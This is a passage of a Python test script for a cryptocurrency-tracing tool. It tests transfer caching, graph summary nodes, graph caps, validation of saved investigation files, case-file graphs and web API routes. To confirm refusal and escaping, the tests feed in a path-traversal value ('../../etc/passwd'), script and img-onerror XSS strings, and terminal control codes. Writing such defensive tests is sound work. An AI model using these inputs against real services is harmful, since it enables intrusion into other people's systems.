    return rc72._page(pay106 + dust106, limit, sort, startblock, endblock)


saved106 = (es106.get_txs, es106.get_internal_txs, ch106.USE_STORE, ch106.OFFLINE, store.DB_PATH)
try:
    es106.get_txs, es106.get_internal_txs = txs106, lambda *a, **k: []
    ch106.USE_STORE, ch106.OFFLINE = True, False
    store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr106-")) / "transfers.sqlite"
    first106 = ch106.transfers(SUM106, "eth")
    n106 = len(CALLS106)
    again106 = ch106.transfers(SUM106, "eth")
    check("a second read of the checksummed address is served from the store, all rows, no request",
          len(first106) == 33 and len(again106) == 33 and len(CALLS106) == n106, f"{len(again106)} {CALLS106[n106:]}")
    rec106 = store.history("eth", LOW106)
    check("the store files the record under the lowercase address, with every row counted",
          rec106 is not None and rec106["rows"] == 33 and store.history("eth", SUM106) is None, str(rec106))
    ch106.OFFLINE = True
    off106 = ch106.transfers(SUM106, "eth")
    check("--offline reads the checksummed address from the store, payouts included",
          len(off106) == 33 and sum(1 for r in off106 if r["value"] >= 9000) == 3, str(len(off106)))
    ch106.OFFLINE = False
    import sqlite3 as sq106
    db106 = sq106.connect(store.DB_PATH)
    db106.execute("UPDATE fetched SET fetched_at = fetched_at - 2 * 86400")
    db106.commit()
    db106.close()
    ext106 = ch106.transfers(SUM106, "eth")
    check("a stale record of the checksummed address is extended and keeps its stored rows",
          len(ext106) == 33 and CALLS106[-1][1] is not None and store.history("eth", LOW106)["rows"] == 33,
          f"{len(ext106)} {CALLS106[-1]} {store.history('eth', LOW106)}")
finally:
    es106.get_txs, es106.get_internal_txs, ch106.USE_STORE, ch106.OFFLINE, store.DB_PATH = saved106

# ---------------------------------------------------------------- graph summaries
section("107. What --branching leaves out: flows(rest=True) and `others` on graph nodes (add-graph-summaries 1.1)")
from chainrecon import chains as ch107, trace as trace107, prices as prices107
SEED107 = "0x" + "a7" * 20
PAY107 = ["0x" + f"{i:040x}" for i in range(1, 44)]
# 43 payees: payee i gets (44 - i) ETH in one transfer, payee 0 a second 1 ETH; one incoming row
ROWS107 = [{"from": SEED107, "to": PAY107[i], "value": float(44 - i), "timestamp": 1_700_000_000 + i,
            "hash": f"0x{i:064x}", "symbol": "ETH"} for i in range(43)]
ROWS107.append({"from": SEED107, "to": PAY107[0], "value": 1.0, "timestamp": 1_700_000_100,
                "hash": "0x" + "f" * 64, "symbol": "ETH"})
ROWS107.append({"from": PAY107[5], "to": SEED107, "value": 3.0, "timestamp": 1_700_000_200,
                "hash": "0x" + "e" * 64, "symbol": "ETH"})


def transfers107(address, chain, limit=1000, asset=None, **kw):
    a = ch107.norm_addr(address, chain)
    return [dict(r) for r in ROWS107 if a in (r["from"], r["to"])]


saved107 = (ch107.transfers, prices107.native_price)
try:
    ch107.transfers, prices107.native_price = transfers107, (lambda chain: None)
    top107 = ch107.flows(SEED107, "eth", 3)
    head107, rest107 = ch107.flows(SEED107, "eth", 3, rest=True)
    check("flows(rest=True) returns the same top list as flows()", head107 == top107, str(head107))
    exp107 = sum(float(44 - i) for i in range(3, 43))
    check("others: 40 counterparties left out, their total and transfer count",
          rest107 == {"count": 40, "value": exp107, "tx": 40}, str(rest107))
    none107 = ch107.flows(SEED107, "eth", 50, rest=True)[1]
    check("nothing left out: others.count is 0", none107["count"] == 0 and none107["value"] == 0, str(none107))
    g107 = trace107.build_graph(SEED107, "eth", 1, 3)
    root107 = next(n for n in g107["nodes"] if n["id"] == SEED107)
    check("the followed seed carries others {count 40, value, tx 40}",
          root107.get("others", {}).get("count") == 40 and root107["others"]["tx"] == 40
          and abs(root107["others"]["value"] - exp107) < 1e-6, str(root107.get("others")))
    check("the graph still draws only branching (3) recipients",
          len({e["to"] for e in g107["edges"]}) == 3, str(len(g107["edges"])))
    check("nodes not followed (depth reached) carry no others",
          all("others" not in n for n in g107["nodes"] if n["id"] != SEED107))
    gin107 = trace107.build_graph(SEED107, "eth", 1, 3, direction="in")
    rin107 = next(n for n in gin107["nodes"] if n["id"] == SEED107)
    check("direction=in: one sender, nothing left out, no others", "others" not in rin107, str(rin107.get("others")))
    tree107, _ = trace107.build(SEED107, "eth", 1, 3)
    check("the terminal tree does not mention what was left out",
          "others" not in str(tree107) and "more" not in str(tree107).lower(), "")
    from chainrecon import export as export107
    gml107 = export107.render(g107, "eth", "graphml")
    # add-graph-groups decision 5: what branching left out is one summary node in exports
    check("GraphML export: the 40 left out are one summary node \"+40 recipients\" joined to the seed",
          f'<node id="others:{SEED107}:out">' in gml107 and "+40 recipients" in gml107
          and '<data key="n_kind">summary</data>' in gml107 and '<data key="n_count">40</data>' in gml107
          and f'source="{SEED107}" target="others:{SEED107}:out"' in gml107, "")
finally:
    ch107.transfers, prices107.native_price = saved107

section("108. Step-graph caps set at server start: serve options and /api/limits (add-graph-summaries 1.2)")
from chainrecon import webapp as web108, steptrace as st108, cli as cli108
c108 = web108.create_app().test_client()
j108 = c108.get("/api/limits").get_json()
check("/api/limits gives the defaults 300 / 3000 / 20 and the maxima 1000 / 10000",
      (j108["nodes"], j108["transfers"], j108["fanout"]) == (300, 3000, 20)
      and j108["max"]["nodes"] == 1000 and j108["max"]["transfers"] == 10000, str(j108))
j108b = web108.create_app(limits=st108.limits(600, 5000, 30)).test_client().get("/api/limits").get_json()
check("a server started with raised caps reports them",
      (j108b["nodes"], j108b["transfers"], j108b["fanout"]) == (600, 5000, 30), str(j108b))
r108 = c108.get("/api/limits", headers={"Sec-Fetch-Site": "cross-site"})
check("/api/limits from another site is 403", r108.status_code == 403, str(r108.status_code))
bad108 = []
for kw108 in ({"nodes": 49}, {"nodes": 1001}, {"transfers": 99}, {"transfers": 10001},
              {"fanout": 4}, {"fanout": 101}, {"nodes": True}, {"nodes": 300.5}):
    try:
        st108.limits(**kw108)
    except ValueError as e:
        bad108.append(str(e))
check("steptrace.limits refuses every value outside its range, naming the option",
      len(bad108) == 8 and "--graph-nodes must be a whole number from 50 to 1000" in bad108[0]
      and "--graph-fanout" in bad108[4], str(bad108))
served108 = []
saved108 = web108.serve
try:
    web108.serve = lambda **kw: served108.append(kw)
    out108 = CliRunner().invoke(cli108.app, ["serve", "--graph-nodes", "5000"])
    check("serve --graph-nodes 5000 fails naming 50 to 1000 and starts no server",
          out108.exit_code == 2 and "from 50 to 1000" in out108.output and not served108,
          f"{out108.exit_code} {out108.output[-200:]}")
    ok108 = CliRunner().invoke(cli108.app, ["serve", "--graph-nodes", "450", "--graph-fanout", "10"])
    check("serve passes the chosen caps to the web app",
          ok108.exit_code == 0 and served108 and served108[0]["limits"] == {"nodes": 450, "transfers": 3000, "fanout": 10},
          f"{ok108.exit_code} {served108}")
finally:
    web108.serve = saved108

section("109. Saved investigation files checked in Python as the page checks them (add-graph-summaries 1.3)")
import copy as copy109
from chainrecon import steptrace as st109
SEED109 = "0x" + "b1" * 20
CP109 = ["0x" + f"{i:040x}" for i in range(1, 121)]


def row109(i, frm, to, value, sym="ETH"):
    return {"key": f"0x{i:064x}:{frm}:{to}::0", "hash": f"0x{i:064x}", "from": frm, "to": to, "value": value,
            "symbol": sym, "timestamp": 1_700_000_000 + i, "counterparty": to if frm == SEED109 else frm,
            "cp_type": "unknown", "cp_label": None}


def step109(address, rows):
    return {"address": address, "keys": [r["key"] for r in rows], "edges": rows}


# 120 recipients, recipient i paid (121 - i) ETH: fan-out 20 draws CP109[0..19]
ROWS109 = [row109(i, SEED109, CP109[i], float(121 - i)) for i in range(120)]
F1_109 = {"chainrecon_steps": 1, "chain": "eth", "asset": "native", "seed": SEED109,
          "saved": "2026-11-21T10:00:00Z", "steps": [step109(SEED109, ROWS109[:5])],
          "notes": {CP109[0]: "first payee"}}
F2_109 = {"chainrecon_steps": 2, "chain": "eth", "asset": "native", "seed": SEED109, "fanout": 20,
          "saved": "2026-11-21T10:00:00Z", "steps": [step109(SEED109, ROWS109)], "notes": {}}
r109 = st109.check_investigation(copy109.deepcopy(F1_109))
check("format 1 file accepted: 6 addresses, 5 transfers, its note kept",
      (r109["addresses"], r109["transfers"], r109["fanout"]) == (6, 5, 20) and r109["file"]["notes"] == {CP109[0]: "first payee"},
      str({k: r109[k] for k in ("addresses", "transfers", "fanout")}))
r109b = st109.check_investigation(copy109.deepcopy(F2_109))
d109 = st109.drawn(SEED109, r109b["file"]["steps"], 20)
sid109 = f"summary:0:{SEED109}:out:ETH"
check("format 2: 120 recipients with fan-out 20 draw 21 addresses and one summary of 100",
      r109b["addresses"] == 22 and len(d109["addresses"]) == 21 and list(d109["summaries"]) == [sid109]
      and len(d109["summaries"][sid109]["members"]) == 100 and CP109[19] in d109["addresses"]
      and CP109[20] not in d109["addresses"], str((r109b["addresses"], list(d109["summaries"]))))
F3_109 = copy109.deepcopy(F2_109)
F3_109["steps"].append({"expand": sid109, "addresses": [CP109[50], CP109[99]]})
d109c = st109.drawn(SEED109, st109.check_investigation(F3_109)["file"]["steps"], 20)
check("an expand step draws its two addresses and the summary holds 98",
      CP109[50] in d109c["addresses"] and len(d109c["summaries"][sid109]["members"]) == 98, "")
F4_109 = copy109.deepcopy(F2_109)
F4_109["steps"].insert(0, step109(SEED109, [row109(500, SEED109, CP109[110], 0.5)]))
d109d = st109.drawn(SEED109, st109.check_investigation(F4_109)["file"]["steps"], 20)
check("a counterparty drawn by an earlier step is never summarised",
      CP109[110] in d109d["addresses"] and CP109[110] not in d109d["summaries"][f"summary:1:{SEED109}:out:ETH"]["members"], "")
F5_109 = copy109.deepcopy(F2_109)
F5_109["steps"].append(step109(CP109[70], [row109(600, CP109[70], "0x" + "cc" * 20, 1.0)]))
d109e = st109.drawn(SEED109, st109.check_investigation(F5_109)["file"]["steps"], 20)
check("a summarised address that a later step starts from leaves the summary",
      CP109[70] in d109e["addresses"] and CP109[70] not in d109e["summaries"][sid109]["members"], "")
check("with fan-out 100 the same file draws 101 addresses and one summary of 20",
      len(st109.drawn(SEED109, r109b["file"]["steps"], 100)["summaries"][sid109]["members"]) == 20, "")


def refused109(f, limits=None):
    try:
        st109.check_investigation(f, limits)
    except st109.InvestigationError as e:
        return str(e)
    return None


bad109 = {}
f = copy109.deepcopy(F1_109); f["chainrecon_steps"] = 3; bad109["format 3"] = refused109(f)
f = copy109.deepcopy(F1_109); f["chainrecon_steps"] = True; bad109["format true"] = refused109(f)
f = copy109.deepcopy(F1_109); f["chain"] = "xrp"; bad109["unknown chain"] = refused109(f)
f = copy109.deepcopy(F1_109); f["seed"] = ""; bad109["empty seed"] = refused109(f)
f = copy109.deepcopy(F2_109); f["fanout"] = 4; bad109["fanout 4"] = refused109(f)
f = copy109.deepcopy(F1_109); f["steps"][0]["edges"][0]["value"] = "1e400"; bad109["value text"] = refused109(f)
f = copy109.deepcopy(F1_109); f["steps"][0]["keys"][0] = "x"; bad109["keys mismatch"] = refused109(f)
f = copy109.deepcopy(F1_109); f["steps"].append(copy109.deepcopy(f["steps"][0])); bad109["twice"] = refused109(f)
f = copy109.deepcopy(F1_109); f["notes"] = {CP109[0]: "x" * 2001}; bad109["long note"] = refused109(f)
f = copy109.deepcopy(F1_109); f["notes"] = {CP109[99]: "not drawn"}; bad109["note off graph"] = refused109(f)
f = copy109.deepcopy(F1_109); f["steps"][0]["edges"][0]["symbol"] = "x" * 1001; bad109["long symbol"] = refused109(f)
f = copy109.deepcopy(F1_109); f["steps"] = [{"expand": "summary:0", "addresses": [CP109[1]]}]; bad109["expand in format 1"] = refused109(f)
big109 = [row109(10_000 + i, SEED109, "0x" + f"{i + 7000:040x}", 1.0) for i in range(10_001)]
f = copy109.deepcopy(F2_109); f["steps"] = [step109(SEED109, big109)]; bad109["10001 transfers"] = refused109(f)
wide109 = [row109(30_000 + i, SEED109, "0x" + f"{i + 9000:040x}", 1.0) for i in range(1100)]
f = copy109.deepcopy(F2_109); f["fanout"] = 100
f["steps"] = [step109("0x" + f"{50_000 + j:040x}", [dict(r, **{"from": "0x" + f"{50_000 + j:040x}",
                                                           "key": r["key"] + f"-{j}"}) for r in wide109[j * 100:(j + 1) * 100]])
              for j in range(11)]
bad109["1100 drawn addresses"] = refused109(f)
check("every bad file is refused with a reason", all(bad109.values()), str({k: v for k, v in bad109.items() if not v}))
check("the reasons name the fault", bad109["unknown chain"] == "unknown chain"
      and "format 1 or 2" in bad109["format 3"] and "2000" in bad109["long note"]
      and "graph caps" in bad109["10001 transfers"] and "graph caps" in bad109["1100 drawn addresses"]
      and "not on the graph" in bad109["note off graph"], str(bad109))
check("a file over the server's caps but within the maxima is refused under those caps",
      refused109(copy109.deepcopy(F2_109), {"nodes": 20, "transfers": 3000, "fanout": 20}) is not None
      and refused109(copy109.deepcopy(F2_109)) is None, "")
f = copy109.deepcopy(F1_109); f["evil"] = "<script>"; f["steps"][0]["edges"][0]["extra"] = 1
check("unknown fields are dropped from the accepted file",
      "evil" not in st109.check_investigation(f)["file"] and "extra" not in st109.check_investigation(f)["file"]["steps"][0]["edges"][0], "")

section("110. Step graphs kept in case files: case add-graph, drop-graph, show (add-graph-summaries 1.4)")
import json as json110, tempfile as tempfile110
from pathlib import Path as Path110
from chainrecon import case as case110, cli as cli110
tmp110 = Path110(tempfile110.mkdtemp(prefix="cr110-"))
saved110 = case110.CASES_DIR
try:
    case110.CASES_DIR = tmp110 / "cases"
    case110.new("graphs110")
    good110 = tmp110 / "steps.json"
    good110.write_text(json110.dumps(F2_109), encoding="utf-8")
    out110 = CliRunner().invoke(cli110.app, ["case", "add-graph", "graphs110", str(good110), "--title", "first hop"])
    c110 = case110.load("graphs110")
    check("case add-graph stores graph 1 with its title, chain, seed and counts",
          out110.exit_code == 0 and case110.graphs(c110)[0]["n"] == 1 and c110["graphs"][0]["title"] == "first hop"
          and (c110["graphs"][0]["addresses"], c110["graphs"][0]["transfers"]) == (22, 120)
          and case110.graph(c110, 1)["seed"] == SEED109, out110.output[-300:])
    for _ in range(2):
        case110.add_graph("graphs110", str(good110))
    case110.drop_graph("graphs110", 2)
    check("numbers stay stable after a drop: 1 and 3 remain",
          [g["n"] for g in case110.graphs(case110.load("graphs110"))] == [1, 3], "")
    case110.add_graph("graphs110", str(good110))
    check("the next graph after a drop is number 4", case110.graphs(case110.load("graphs110"))[-1]["n"] == 4, "")
    bad110 = tmp110 / "bad.json"
    bad110.write_text(json110.dumps({"hello": 1}), encoding="utf-8")
    before110 = (case110.CASES_DIR / "graphs110.json").read_text(encoding="utf-8")
    o110 = CliRunner().invoke(cli110.app, ["case", "add-graph", "graphs110", str(bad110)])
    check("a file that is not an investigation is refused and the case is unchanged",
          o110.exit_code != 0 and "not a ChainRecon investigation file" in o110.output
          and json110.loads((case110.CASES_DIR / "graphs110.json").read_text(encoding="utf-8"))["graphs"]
          == json110.loads(before110)["graphs"], o110.output[-200:])
    huge110 = tmp110 / "huge.json"
    huge110.write_text(" " * 10_000_001 + "{}", encoding="utf-8")
    try:
        case110.add_graph("graphs110", str(huge110)); e110 = None
    except case110.CaseError as e:
        e110 = str(e)
    check("a file over 10 MB is refused before it is parsed", e110 and "10 MB" in e110, str(e110))
    for _ in range(17):
        case110.add_graph("graphs110", str(good110))
    try:
        case110.add_graph("graphs110", str(good110)); e110b = None
    except case110.CaseError as e:
        e110b = str(e)
    check("the 21st graph is refused naming the limit of 20",
          len(case110.graphs(case110.load("graphs110"))) == 20 and e110b and "20" in e110b, str(e110b))
    case110.new("hostile110")
    case110.add_graph("hostile110", str(good110), title="[bold red]x[/bold red]\x1b[2J")
    sh110 = CliRunner().invoke(cli110.app, ["case", "show", "hostile110"])
    check("case show lists the graph with its title escaped (no markup run, no control codes)",
          sh110.exit_code == 0 and "Step graphs" in sh110.output and "[bold" in sh110.output and "red]x" in sh110.output
          and "\x1b" not in sh110.output, sh110.output[-400:])
    d110 = CliRunner().invoke(cli110.app, ["case", "drop-graph", "hostile110", "7"])
    check("drop-graph of a missing number says so", "no graph with that number" in d110.output, d110.output)
    old110 = json110.loads((case110.CASES_DIR / "hostile110.json").read_text(encoding="utf-8"))
    check("the case format stays 1 with an optional graphs list", old110["chainrecon_case"] == 1 and isinstance(old110["graphs"], list), "")
finally:
    case110.CASES_DIR = saved110

section("111. Case graphs in the web UI: GET /api/cases and /api/case-graph, read-only (add-graph-summaries 1.5)")
from chainrecon import webapp as web111, chains as ch111
tmp111 = Path110(tempfile110.mkdtemp(prefix="cr111-"))
saved111 = (case110.CASES_DIR, ch111.OFFLINE)
try:
    case110.CASES_DIR = tmp111 / "cases"
    case110.new("theft")
    case110.add_graph("theft", str(good110), title="first hop")
    case110.new("empty")
    (case110.CASES_DIR / "broken.json").write_text("{not json", encoding="utf-8")
    c111 = web111.create_app().test_client()
    mtimes111 = {q.name: q.stat().st_mtime_ns for q in case110.CASES_DIR.iterdir()}
    l111 = c111.get("/api/cases").get_json()
    byname111 = {c["name"]: c for c in l111}
    check("/api/cases lists the cases with their graphs, skips an unreadable file",
          set(byname111) == {"theft", "empty"} and byname111["theft"]["graphs"][0]["title"] == "first hop"
          and byname111["theft"]["graphs"][0]["addresses"] == 22 and byname111["empty"]["graphs"] == []
          and "graph" not in byname111["theft"]["graphs"][0], str(l111)[:300])
    g111 = c111.get("/api/case-graph?case=theft&n=1")
    check("/api/case-graph returns the stored file", g111.status_code == 200
          and g111.get_json()["seed"] == SEED109 and g111.get_json()["chainrecon_steps"] == 2, str(g111.status_code))
    codes111 = {q: c111.get("/api/case-graph?" + q).status_code for q in (
        "case=../../etc/passwd&n=1", "case=x.json&n=1", "case=..&n=1", "case=a/b&n=1", "case=&n=1",
        "case=theft&n=0", "case=theft&n=x", "case=theft", "case=nope&n=1", "case=theft&n=9")}
    check("path-like names and bad n give 400; unknown case or graph 404",
          all(codes111[q] == 400 for q in list(codes111)[:8])
          and codes111["case=nope&n=1"] == 404 and codes111["case=theft&n=9"] == 404, str(codes111))
    raw111 = json110.loads((case110.CASES_DIR / "theft.json").read_text(encoding="utf-8"))
    raw111["graphs"][0]["graph"]["steps"] = [step109(SEED109, big109)]
    (case110.CASES_DIR / "theft.json").write_text(json110.dumps(raw111), encoding="utf-8")
    e111 = c111.get("/api/case-graph?case=theft&n=1")
    check("a stored graph edited to 10001 transfers gives 400 naming the caps",
          e111.status_code == 400 and "graph caps" in e111.get_json()["error"], str(e111.get_json())[:200])
    cs111 = c111.get("/api/cases", headers={"Sec-Fetch-Site": "cross-site"})
    cg111 = c111.get("/api/case-graph?case=empty&n=1", headers={"Sec-Fetch-Site": "cross-site"})
    check("both routes refuse other sites (403)", cs111.status_code == 403 and cg111.status_code == 403, "")
    ch111.OFFLINE = True
    check("both routes answer under --offline",
          c111.get("/api/cases").status_code == 200 and c111.get("/api/case-graph?case=empty&n=1").status_code == 404, "")
    check("no route wrote a case file",
          all(q.stat().st_mtime_ns == mtimes111[q.name] for q in case110.CASES_DIR.iterdir() if q.name != "theft.json")
          and not list(case110.CASES_DIR.glob("*.tmp")), "")
finally:
    case110.CASES_DIR, ch111.OFFLINE = saved111

section("112. Summary nodes, expansion, auto-trace summaries, caps and file format 2 in the page (add-graph-summaries 2.1-2.5)")
G112 = ("short", "STEP_ROW", "LIMITS", "LIMITS_MAX", "drawnSet", "autoSummaries", "withAutoSummaries", "txCount", "journalGraph")
defs112 = "\n".join(js_decl100(n) for n in (
    "esc", "safeUrl", "card", "kv", "pill", "fmtVal", "shortCp") + G112 + (
    "capRefusal", "addStep", "expandStep", "EXPLORER", "NON_EVM", "NOTE_MAX", "INV_FORMAT", "CHAINS", "NODE_FIELDS",
    "ARROW_FIELDS", "ROW_FIELDS", "isObj", "own", "fieldOk", "shaped", "capsText", "investigationFile", "readInvestigation",
    "SUM_LIST_MAX", "summaryHtml", "autoSummaryHtml", "caseGraphsHtml"))
# the files of section 109, good and bad, for both checks
files112 = {"f1": F1_109, "f2": F2_109, "f3": F3_109, "f4": F4_109, "f5": F5_109}
def mut112(base, fn):
    x = copy109.deepcopy(base); fn(x); return x
files112.update({
    "format3": mut112(F1_109, lambda x: x.update(chainrecon_steps=3)),
    "chain": mut112(F1_109, lambda x: x.update(chain="xrp")),
    "seed": mut112(F1_109, lambda x: x.update(seed="")),
    "fanout4": mut112(F2_109, lambda x: x.update(fanout=4)),
    "value": mut112(F1_109, lambda x: x["steps"][0]["edges"][0].update(value="1")),
    "keys": mut112(F1_109, lambda x: x["steps"][0]["keys"].__setitem__(0, "x")),
    "twice": mut112(F1_109, lambda x: x["steps"].append(copy109.deepcopy(x["steps"][0]))),
    "note": mut112(F1_109, lambda x: x.update(notes={CP109[0]: "x" * 2001})),
    "offgraph": mut112(F1_109, lambda x: x.update(notes={CP109[99]: "summarised, not drawn"})),
    "expand1": mut112(F1_109, lambda x: x.update(steps=[{"expand": "summary:0", "addresses": [CP109[1]]}])),
    "big": mut112(F2_109, lambda x: x.update(steps=[step109(SEED109, big109)])),
    "auto": {"chainrecon_steps": 2, "chain": "eth", "asset": "native", "seed": SEED109, "fanout": 20, "notes": {},
             "steps": [{"auto": True, "address": SEED109, "graph": {"symbol": "ETH", "direction": "out", "history_cut": [],
                        "nodes": [{"id": SEED109, "root": True, "level": 0, "others": {"count": 40, "value": 12.5, "tx": 41}},
                                  {"id": CP109[0], "level": 1}],
                        "edges": [{"from": SEED109, "to": CP109[0], "value": 9, "tx": 4}]}},
                       step109(SEED109, [row109(700, SEED109, CP109[0], 1.0), row109(701, SEED109, CP109[1], 2.0)])]},
})
py112 = {}
for k, f in files112.items():
    try:
        r = st109.check_investigation(copy109.deepcopy(f))
        py112[k] = [r["addresses"], r["transfers"]]
    except st109.InvestigationError as e:
        py112[k] = "refused: " + str(e)
node112 = shutil100.which("node")
if node112 and "function drawnSet(" in defs112 and "function expandStep(" in defs112:
    script112 = defs112 + "\nconst EVIL=" + json100.dumps(EVIL100) + ", FILES=" + json100.dumps(files112) + r""";
let journal=null, redraws=0; function redraw(){ redraws++; }
const out={};
// the same files through the page's check, under the maximum caps (as the Python check)
Object.assign(LIMITS,{nodes:1000,transfers:10000});
out.parity={};
for(const [k,f] of Object.entries(FILES)){
  try{ const J=readInvestigation(JSON.stringify(f)).journal, g=journalGraph(J); out.parity[k]=[g.nodes.length,txCount(g)]; }
  catch(e){ out.parity[k]='refused: '+e.message; }
}
Object.assign(LIMITS,{nodes:300,transfers:3000,fanout:20});
const SEED=FILES.f2.seed, rows=FILES.f2.steps[0].edges;
// a step of 120 recipients: 20 drawn, one summary of 100
journal={seed:SEED,chain:'eth',asset:'native',fanout:20,steps:[],notes:{},dirty:false};
out.add=addStep(SEED,rows);
let g=journalGraph(journal), sums=g.nodes.filter(n=>n.sum);
out.step={nodes:g.nodes.length, sums:sums.map(n=>[n.id,n.short,n.summary.members.length,n.tx]), tx:txCount(g),
  arrowToSum:g.edges.filter(e=>e.to===sums[0].id).map(e=>[e.tx,e.summary,e.rows.length]),
  biggest:sums[0].summary.members[0].address, drawn20:g.nodes.some(n=>n.id===rows[19].to), drawn21:g.nodes.some(n=>n.id===rows[20].to)};
// expand two
const sid=sums[0].id, two=[rows[50].to,rows[99].to];
out.expand=expandStep(sid,two);
g=journalGraph(journal);
out.afterExpand={short:g.nodes.find(n=>n.id===sid).short, drawn:two.every(a=>g.nodes.some(n=>n.id===a&&!n.sum)), steps:journal.steps.length};
journal.steps.pop(); g=journalGraph(journal);
out.undoExpand=g.nodes.find(n=>n.id===sid).short;
journal.steps.pop(); g=journalGraph(journal);
out.undoStep=g.nodes.length;
// an already drawn counterparty is never summarised
journal.steps.push({address:SEED,keys:['pre'],edges:[{key:'pre',hash:'h',from:SEED,to:rows[110].to,value:0.5,symbol:'ETH',timestamp:1,counterparty:rows[110].to,cp_type:'unknown',cp_label:null}]});
addStep(SEED,rows); g=journalGraph(journal);
out.preDrawn=g.nodes.some(n=>n.id===rows[110].to&&!n.sum)&&!g.nodes.find(n=>n.sum).summary.members.some(m=>m.address===rows[110].to);
// summaries keep a step within the cap: 270 addresses, then 200 new counterparties of one address
const many=(n,from,base,v)=>Array.from({length:n},(_,i)=>({key:`${from}-${base+i}`,hash:'h',from,to:`0x${base+i}`,value:v,symbol:'ETH',timestamp:i,counterparty:`0x${base+i}`,cp_type:'unknown',cp_label:null}));
journal={seed:'0xs',chain:'eth',asset:'native',fanout:20,steps:[],notes:{},dirty:false};
for(let i=0;i<14;i++) addStep('0xs',many(19,'0xs',1000+i*19,1));   // steps of at most 20: nothing summarised
addStep('0xs',many(3,'0xs',2000,1));
out.at270=journalGraph(journal).nodes.length;
out.wide=addStep('0xs',many(200,'0xs',5000,0.1));
out.after=journalGraph(journal).nodes.length;
// expansion past the cap is refused whole
const s2=journalGraph(journal).nodes.find(n=>n.sum);
out.expandRefused=expandStep(s2.id,s2.summary.members.map(m=>m.address).slice(0,20));
out.stepsAfterRefusal=journal.steps.length;
// auto trace: others drawn as a summary node, its arrow not counted
const A={symbol:'ETH',direction:'out',history_cut:[],nodes:[{id:'0xa',short:'0xa',root:true,level:0,others:{count:40,value:12.5,tx:41,usd:null}},{id:'0xb',short:'0xb',level:1}],
  edges:[{from:'0xa',to:'0xb',value:9,tx:4}]};
const w=withAutoSummaries(A), an=w.nodes.find(n=>n.sum);
out.auto={short:an&&an.short, level:an&&an.level, tx:txCount(w), arrow:w.edges.filter(e=>e.summary).map(e=>[e.from===('0xa'),e.left])};
const inA=withAutoSummaries({...A,direction:'in'});
out.autoIn=inA.nodes.find(n=>n.sum).short+' '+(inA.edges.find(e=>e.summary).to==='0xa');
const JA={seed:'0xa',chain:'eth',asset:'native',fanout:20,steps:[{auto:true,address:'0xa',graph:A}],notes:{}};
out.autoInJournal=journalGraph(JA).nodes.filter(n=>n.sum).length;
out.untouched=JSON.stringify(withAutoSummaries({...A,nodes:[A.nodes[1]]}))===JSON.stringify({...A,nodes:[A.nodes[1]]});
// panels: hostile labels as text
const sn={...sums[0]}; sn.summary={...sn.summary,symbol:EVIL,members:[{address:EVIL,value:1,tx:1,cp_label:EVIL,cp_type:EVIL}]};
out.sumHtml=summaryHtml(sn,[]);
out.autoHtml=autoSummaryHtml({auto:{address:EVIL,direction:'out',count:3,value:1,tx:3,symbol:EVIL}});
out.casesHtml=caseGraphsHtml([{name:EVIL,graphs:[{n:1,title:EVIL,chain:'eth',seed:EVIL,addresses:2,transfers:3}]},{name:'empty',graphs:[]}]);
out.noCases=caseGraphsHtml([]);
// format 2 round trip with an expansion; format 1 drawn with the server's fan-out
journal={seed:SEED,chain:'eth',asset:'native',fanout:20,steps:[],notes:Object.create(null),dirty:true};
addStep(SEED,rows); expandStep(sid,two); journal.notes[rows[50].to]='expanded one';
const file=investigationFile(journal), back=readInvestigation(JSON.stringify(file)).journal;
out.round=[file.chainrecon_steps,file.fanout,file.steps[1].expand===sid,JSON.stringify(journalGraph(back))===JSON.stringify(journalGraph(journal)),Object.keys(back.notes).length];
LIMITS.fanout=50;
const f1=readInvestigation(JSON.stringify({...file,chainrecon_steps:1,fanout:undefined,steps:[file.steps[0]],notes:{}})).journal;
out.f1fanout=[f1.fanout, journalGraph(f1).nodes.find(n=>n.sum).summary.members.length];
process.stdout.write(JSON.stringify(out));
"""
    o112 = sp100.run([node112, "-"], input=script112, capture_output=True, text=True, timeout=60)
    r112 = json100.loads(o112.stdout) if o112.returncode == 0 else {}
    err112 = o112.stderr[:400] or str(r112)[:400]
    par112 = r112.get("parity", {})
    same112 = {k: (py112[k], par112.get(k)) for k in py112
               if (isinstance(py112[k], str)) != (isinstance(par112.get(k), str))
               or (not isinstance(py112[k], str) and py112[k] != par112.get(k))}
    check("the page and steptrace.check_investigation accept and refuse the same files and count them alike",
          par112 and not same112, str(same112)[:600] or err112)
    check("the reasons agree where both refuse",
          all(par112.get(k) == py112[k] for k in ("format3", "chain", "fanout4", "note", "offgraph", "big", "twice")), 
          str({k: (py112[k], par112.get(k)) for k in ("format3", "chain", "fanout4", "note", "offgraph", "big", "twice")})[:600])
    st112 = r112.get("step", {})
    check("120 recipients with fan-out 20: 20 drawn and one '+100 addresses' node with one arrow of 100 transfers",
          r112.get("add") == {"added": 120, "refused": None} and st112.get("nodes") == 22
          and st112.get("sums", [[None]])[0][1:] == ["+100 addresses", 100, 100] and st112.get("tx") == 120
          and st112.get("arrowToSum") == [[100, True, 100]] and st112.get("drawn20") is True and st112.get("drawn21") is False,
          str(st112)[:400] or err112)
    check("Expand chosen draws two addresses as one step and the summary reads +98; Undo takes each step back",
          r112.get("expand") == {"added": 2, "refused": None} and r112.get("afterExpand") == {"short": "+98 addresses", "drawn": True, "steps": 2}
          and r112.get("undoExpand") == "+100 addresses" and r112.get("undoStep") == 1, str(r112)[:400])
    check("a counterparty drawn by an earlier step is drawn as itself, not summarised", r112.get("preDrawn") is True, "")
    check("270 addresses and a step of 200 new counterparties: added with 20 and one summary (291 drawn)",
          r112.get("at270") == 270 and r112.get("wide") == {"added": 200, "refused": None} and r112.get("after") == 291,
          str((r112.get("at270"), r112.get("wide"), r112.get("after"))))
    check("an expansion past the address cap is refused whole, naming the cap",
          r112.get("expandRefused") == {"added": 0, "refused": "the graph holds at most 300 addresses (291 now); nothing added"}
          and r112.get("stepsAfterRefusal") == 16, str(r112.get("expandRefused")))
    au112 = r112.get("auto", {})
    check("an auto trace's others is drawn as '+40 more recipients' one hop on, its arrow marked left and not counted",
          au112.get("short") == "+40 more recipients" and au112.get("level") == 1 and au112.get("tx") == 4
          and au112.get("arrow") == [[True, True]] and r112.get("autoIn") == "+40 more senders true"
          and r112.get("autoInJournal") == 1 and r112.get("untouched") is True, str(au112) + str(r112.get("autoIn")))
    h112 = r112.get("sumHtml", "") + r112.get("autoHtml", "") + r112.get("casesHtml", "")
    check("summary, left-out and case-graph panels show hostile text as text",
          h112 and "<img" not in h112 and h112.count("&lt;img src=x onerror=alert(1)&gt;") >= 5
